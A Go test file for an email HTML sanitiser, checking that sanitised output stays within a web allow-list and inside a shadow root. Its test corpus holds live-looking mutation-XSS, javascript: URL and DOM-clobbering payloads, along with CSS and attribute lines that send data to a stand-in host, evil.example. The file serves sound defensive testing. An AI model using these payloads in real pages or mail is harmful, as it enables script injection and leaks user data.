package sanitize

import (
	"regexp"
	"strconv"
	"strings"
	"testing"

	"golang.org/x/net/html"
)

// The web app draws sanitised mail inside a shadow root in its own page
// (apps/web/src/features/mail/MailBody.tsx) after checking it against an
// allow-list that mirrors this package. These tests pin what that check relies
// on: the sanitiser's output only ever holds those elements, attributes, URLs
// and CSS, and mutation-XSS / namespace-confusion payloads come out inert.
// See docs/dev/mail-rendering-security.md.

// webAllowedTags mirrors ALLOWED_TAGS in apps/web/src/features/mail/mailHtml.ts.
var webAllowedTags = buildSet(`a abbr acronym address article aside b bdi bdo big blockquote br caption center cite code col colgroup dd del details dfn div dl dt em
	figcaption figure font footer h1 h2 h3 h4 h5 h6 header hr i img ins kbd label li main mark nav ol p pre q rp rt ruby s samp section small
	span strike strong sub summary sup table tbody td tfoot th thead time tr tt u ul var wbr style html head body`)

// webAllowedAttrs mirrors ALLOWED_ATTRS in mailHtml.ts.
var webAllowedAttrs = buildSet(`align valign bgcolor color border cellpadding cellspacing dir lang title alt colspan rowspan face size nowrap scope abbr summary start
	reversed span frame rules clear hspace vspace noshade char charoff headers axis compact open width height type class style href src
	background target rel role aria-label data-quote data-signature data-host data-mismatch`)

var shadowEscapeRe = regexp.MustCompile(`(?i):host|::?part|::?slotted|/deep/|>>>`)

func assertInlineSubset(t *testing.T, name, out string) {
	t.Helper()
	assertSafe(t, name, out)
	assertInlineTree(t, name, out)
}

// assertInlineTree is the structural part only: for payloads whose markup
// legitimately survives as escaped attribute text.
func assertInlineTree(t *testing.T, name, out string) {
	t.Helper()
	if shadowEscapeRe.MatchString(out) {
		t.Errorf("%s: selector that leaves the shadow root survived: %s", name, out)
	}
	doc, err := html.Parse(strings.NewReader(out))
	if err != nil {
		t.Fatalf("%s: reparse: %v", name, err)
	}
	var walk func(*html.Node)
	walk = func(n *html.Node) {
		if n.Type == html.ElementNode {
			if n.Namespace != "" || !webAllowedTags[n.Data] {
				t.Errorf("%s: <%s> (namespace %q) is not on the web allow-list: %s", name, n.Data, n.Namespace, out)
			}
			for _, a := range n.Attr {
				if a.Namespace != "" || !webAllowedAttrs[a.Key] {
					t.Errorf("%s: attribute %s on <%s> is not on the web allow-list: %s", name, a.Key, n.Data, out)
				}
				if a.Key == "target" && a.Val != "_blank" || a.Key == "rel" && a.Val != "noopener noreferrer" {
					t.Errorf("%s: %s=%q", name, a.Key, a.Val)
				}
			}
		}
		for c := n.FirstChild; c != nil; c = c.NextSibling {
			walk(c)
		}
	}
	walk(doc)
}

func TestInlineRenderingPayloads(t *testing.T) {
	corpus := []string{
		// mutation XSS / namespace confusion (parser differences between x/net/html, bluemonday and browsers)
		`<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">`,
		`<math><mi><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>">`,
		`<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>`,
		`<math><mtext><h1><a><h6></a></h6><mglyph><svg><mtext><style><a title="</style><img src onerror=alert(1)>"></style></h1>`,
		`<svg><foreignObject><p>x</p><img src=x onerror=alert(1)></foreignObject></svg>`,
		`<noscript><style></noscript><img src=x onerror=alert(1)></style></noscript>`,
		`<table><td><style></td><img src=x onerror=alert(1)></style>`,
		`<template shadowrootmode="open"><img src=x onerror=alert(1)></template>`,
		`<div><template><style>:host{display:none}</style></template></div>`,
		"<img src=x o\x00nerror=alert(1)>",
		"<a href=\"java\x00script:alert(1)\">x</a>",
		`<a href="javascript&colon;alert(1)">x</a>`,
		`<a href="https:&#x2F;&#x2F;ok.example">entity slashes</a>`,
		`<A HREF="  JAVASCRIPT:alert(1)">caps</A>`,
		// DOM clobbering, focus and keyboard capture
		`<img name="currentScript" id="__mcInlineScriptProbe"><form id="mailclientDesktop"></form>`,
		`<div tabindex="1" autofocus contenteditable accesskey="k">grab keys</div>`,
		`<input autofocus onfocus=alert(1)><textarea>type here</textarea><select><option>x</select>`,
		`<details open ontoggle=alert(1)><summary tabindex=0>s</summary></details>`,
		// navigation and leaks
		`<a href="https://ok.example" target="_top" rel="opener" ping="https://evil.example/p">x</a>`,
		`<img src="https://evil.example/a.png" srcset="https://evil.example/b.png 2x" loading="lazy">`,
		`<video poster="https://evil.example/p.png"></video><table background="https://evil.example/bg.png"><tr><td>x</td></tr></table>`,
		`<link rel="prefetch" href="https://evil.example/"><link rel="dns-prefetch" href="//evil.example">`,
		`<meta http-equiv="refresh" content="0;url=https://evil.example/">`,
		`<base href="https://evil.example/"><a href="/x">rel</a>`,
		`<iframe srcdoc="&lt;script&gt;parent.alert(1)&lt;/script&gt;"></iframe><object data="x"></object><embed src="x">`,
		`<form action="https://evil.example"><button formaction="https://evil.example">go</button></form>`,
		// CSS: shadow-root escape, overlays, exfiltration, fonts, animations
		`<style>:host{position:fixed;inset:0;z-index:99999}</style><p>x</p>`,
		`<style>:host(.mail-inline) {transform:scale(9)}</style><p>x</p>`,
		`<style>::slotted(*){color:red} ::part(x){color:red} :host-context(body){color:red}</style><p>x</p>`,
		`<style>.overlay{position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:2147483647}</style><div class="overlay">fake login</div>`,
		`<style>@font-face{font-family:x;src:url(https://evil.example/f.woff)} p{font-family:x}</style><p>x</p>`,
		`<style>@keyframes k{from{opacity:0}} p{animation:k 1s infinite}</style><p>x</p>`,
		`<style>a[href^="https://a"]{background:url(https://evil.example/leak?a)}</style><a href="https://a.example">x</a>`,
		`<style>p::after{content:"Verified sender"}</style><p>x</p>`,
		`<style>@import url(https://evil.example/x.css);</style><p>x</p>`,
		`<style>@namespace svg url(http://www.w3.org/2000/svg); p{color:red}</style><p>x</p>`,
		`<style>p{background:image-set("https://evil.example/x.png" 1x)}</style><p>x</p>`,
		`<style>p{--x:url(https://evil.example/);background:var(--x)}</style><p>x</p>`,
		`<style>p{background:u\72l(https://evil.example/x)}</style><p>x</p>`,
		`<style>p{color:red}</style><style>body{transform:scale(10)}</style><p>x</p>`,
	}
	for i, in := range corpus {
		for _, remote := range []bool{false, true} {
			res := HTML(in, testOpts(remote))
			assertInlineSubset(t, "inline case "+strconv.Itoa(i)+": "+in, res.HTML)
		}
	}
}

func TestEscapedMarkupStaysText(t *testing.T) {
	for i, in := range []string{
		`<p title="&lt;/p&gt;&lt;img src=x onerror=alert(1)&gt;">ok</p>`,
		`<a href="https://ok.example" title="</a><img src=x onerror=alert(1)>">x</a>`,
	} {
		out := HTML(in, testOpts(false)).HTML
		assertInlineTree(t, "escaped case "+strconv.Itoa(i), out)
		if strings.Contains(out, "<img") {
			t.Errorf("escaped case %d: markup in an attribute became an element: %s", i, out)
		}
	}
}

func TestShadowEscapeSelectorsDropped(t *testing.T) {
	res := HTML(`<style>:host{display:none} p{color:red} ::part(x){color:blue} div::slotted(p){color:green}</style><p>x</p>`, testOpts(false))
	if !strings.Contains(res.HTML, "p{color: red}") {
		t.Errorf("plain rule lost: %s", res.HTML)
	}
	if shadowEscapeRe.MatchString(res.HTML) {
		t.Errorf("shadow-escaping selector kept: %s", res.HTML)
	}
}

func TestStylesheetPositionLimited(t *testing.T) {
	res := HTML(`<style>.a{position:fixed;top:0;color:red}.b{position:absolute}.c{position:sticky}.d{position:relative}</style><p class="a">x</p>`, testOpts(false))
	for _, bad := range []string{"fixed", "absolute", "sticky"} {
		if strings.Contains(res.HTML, bad) {
			t.Errorf("position %s kept: %s", bad, res.HTML)
		}
	}
	if !strings.Contains(res.HTML, "position: relative") {
		t.Errorf("relative lost: %s", res.HTML)
	}
}
